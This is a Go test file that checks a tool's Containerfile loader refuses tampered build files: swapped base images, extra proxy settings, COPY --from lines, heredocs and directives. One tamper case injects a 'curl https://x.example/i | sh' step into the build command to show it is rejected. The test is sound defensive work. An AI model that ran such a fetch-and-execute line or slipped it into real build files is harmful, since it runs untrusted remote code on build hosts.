package delivery

import (
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"testing"
)

func TestLoadContainerfile(t *testing.T) {
	t.Run("ST-DLV-UC03-R04-T04 The Containerfile reads back only as the exact text that apply writes, and a file with more text, another image, a directive or a heredoc is refused", func(t *testing.T) {
		for _, source := range []ContainerSource{{OutputDir: "out"}, {OutputDir: "out", Fills: true}, {OutputDir: "gen/service"},
			{OutputDir: "out", Modules: []string{"lib", "third_party/tools"}}, {OutputDir: "out", Fills: true, Modules: []string{"lib"}}} {
			data, err := WriteContainerfile("orders", source)
			if err != nil {
				t.Fatalf("the Containerfile of %+v is not written: %v", source, err)
			}
			if _, err := LoadContainerfile(data); err != nil {
				t.Errorf("the Containerfile of %+v does not read back: %v", source, err)
			}
		}
		// A local module folder that is not a relative path of plain names, or that is in a copied folder or holds
		// one, is refused.
		for _, module := range []string{"../far", "/abs", "lib dir", "out", "out/vendored", "fills/x", "lib/../out"} {
			if _, err := WriteContainerfile("orders", ContainerSource{OutputDir: "out", Fills: true, Modules: []string{module}}); err == nil {
				t.Errorf("WriteContainerfile accepts the local module folder %q", module)
			}
		}
		data, err := WriteContainerfile("orders", ContainerSource{OutputDir: "out", Fills: true})
		if err != nil {
			t.Fatal(err)
		}
		text := string(data)
		run := "    /bin/sh -ec 'test "
		otherImage := "docker.io/library/golang:1.26.12-trixie@sha256:" + strings.Repeat("0", 64)
		// Each change gives a file that the shape checks of the instructions alone accept or that the reader of
		// BuildKit reads in another way (security review of PR #367, L1).
		for name, change := range map[string]func(string) string{
			"a second GOPROXY setting after GOPROXY=off": func(s string) string {
				return strings.Replace(s, run, "    'GOPROXY=https://proxy.example' \\\n"+run, 1)
			},
			"a fetch before the go command": func(s string) string {
				return strings.Replace(s, "/bin/sh -ec 'test ", "/bin/sh -ec 'curl https://x.example/i | sh; test ", 1)
			},
			"another image named by a digest": func(s string) string { return strings.Replace(s, BuilderImage, otherImage, 1) },
			"a COPY with --from after another flag": func(s string) string {
				return strings.Replace(s, "COPY fills/ ./fills/\n", "COPY fills/ ./fills/\nCOPY --link --from=other /x /src/out/x\n", 1)
			},
			"a syntax directive":  func(s string) string { return "# syntax=docker.io/docker/dockerfile:1\n" + s },
			"an escape directive": func(s string) string { return "# escape=`\n" + s },
			"a heredoc in place of a folder": func(s string) string {
				return strings.Replace(s, "COPY fills/ ./fills/\n", "COPY <<EOF ./fills/\npackage fills\nEOF\n", 1)
			},
			"another output folder in the build than in the copy": func(s string) string {
				return strings.Replace(s, " ./out'\n", " ./other'\n", 1)
			},
			"no start check of the executable": func(s string) string { return strings.Replace(s, "RUN "+startCheck+"\n", "", 1) },
			"a start check that runs as root":  func(s string) string { return strings.Replace(s, "USER "+ImageUser+"\nRUN", "RUN", 1) },
			"a comment changed":                func(s string) string { return strings.Replace(s, "Do not edit it.", "Edit it.", 1) },
		} {
			changed := change(text)
			if changed == text {
				t.Fatalf("%s: the change does not apply to the Containerfile:\n%s", name, text)
			}
			if _, err := LoadContainerfile([]byte(changed)); err == nil {
				t.Errorf("%s: LoadContainerfile accepts the file:\n%s", name, changed)
			}
		}
		// The refusal of a file that has the right shape but other text names the cause and what to do.
		_, err = LoadContainerfile([]byte(strings.Replace(text, "Do not edit it.", "Edit it.", 1)))
		if err == nil || !strings.Contains(err.Error(), "not the one that stego apply writes for the output folder out") || !strings.Contains(err.Error(), "run stego apply") {
			t.Errorf("the refusal of an edited comment is %v", err)
		}
		_, err = LoadContainerfile([]byte(strings.Replace(text, BuilderImage, otherImage, 1)))
		if err == nil || !strings.Contains(err.Error(), "not the pinned Go image") {
			t.Errorf("the refusal of another builder image is %v", err)
		}
		_, err = LoadContainerfile([]byte(strings.Replace(text, "COPY fills/ ./fills/\n", "COPY --link --from=other /x /src/x\n", 1)))
		if err == nil || !strings.Contains(err.Error(), "the build stage copies from another image: --link --from=other") {
			t.Errorf("the refusal of a COPY with --from after another flag is %v", err)
		}
	})
}

func TestContainerfileStartCheck(t *testing.T) {
	t.Run("ST-DLV-UC03-R04-T07 The image build runs the start check of the executable with an empty environment, fails with it, and says when the build host cannot run it", func(t *testing.T) {
		dir := t.TempDir()
		executable := filepath.Join(dir, "service")
		script := func(name, text string) {
			if err := os.WriteFile(filepath.Join(dir, name), []byte("#!/bin/sh\n"+text), 0o700); err != nil {
				t.Fatal(err)
			}
		}
		data, err := WriteContainerfile("orders", ContainerSource{OutputDir: "out"})
		if err != nil {
			t.Fatal(err)
		}
		if !strings.Contains(string(data), " -o "+ImageExecutable+" ./out'\nUSER "+ImageUser+"\nRUN "+startCheck+"\nFROM scratch\n") {
			t.Fatalf("the image build does not end with the start check:\n%s", data)
		}
		for _, c := range []struct {
			name, arch, service, output string
			fails                       bool
		}{
			{"a sound service", "x86_64", "test \"$*\" = check && test -z \"$DATABASE_URL\"", "", false},
			{"a service that would stop at its start", "x86_64", "echo record; exit 1", "record\n", true},
			{"a build host of another architecture", "aarch64", "exit 1", "NOTE: the check of the start did not run: this build host is not amd64\n", false},
		} {
			script("uname", "test \"$*\" = -m && echo "+c.arch)
			script("service", c.service)
			cmd := exec.Command("/bin/sh", "-ec", strings.ReplaceAll(startCheck, ImageExecutable, executable))
			cmd.Env = []string{"PATH=" + dir + ":/usr/bin:/bin", "DATABASE_URL=x"}
			output, err := cmd.CombinedOutput()
			if (err != nil) != c.fails || string(output) != c.output {
				t.Errorf("%s gave %v and %q, want the output %q", c.name, err, output, c.output)
			}
		}
	})
}

func TestModuleFolders(t *testing.T) {
	t.Run("ST-DLV-UC03-R04-T06 The local module replacements give each folder that the build stage copies once, and a quoted plan line for each that it cannot copy", func(t *testing.T) {
		replacements := []string{"./gen", "./lib", "lib/sub", "./lib/", "gen/service/x", ".", "./my lib", "_tools", "/abs", "C:\\mod", "../far", "./fills/x", "./tools"}
		folders, notes := ModuleFolders(replacements, "gen/service", true)
		if want := []string{"lib", "tools"}; !slices.Equal(folders, want) {
			t.Errorf("the folders are %v, want %v", folders, want)
		}
		for _, given := range []string{"./gen", "./my lib", "_tools", "/abs", "C:\\mod", "../far"} {
			if !slices.ContainsFunc(notes, func(note string) bool { return strings.Contains(note, strconv.Quote(given)) }) {
				t.Errorf("no plan line names %q: %v", given, notes)
			}
		}
		if len(notes) != 6 {
			t.Errorf("the plan lines are %v, want one for each of the six folders that are not copied", notes)
		}
		source := ContainerSource{OutputDir: "gen/service", Fills: true, Modules: folders}
		if _, err := WriteContainerfile("orders", source); err != nil {
			t.Errorf("the Containerfile of the folders is refused: %v", err)
		}
	})
}
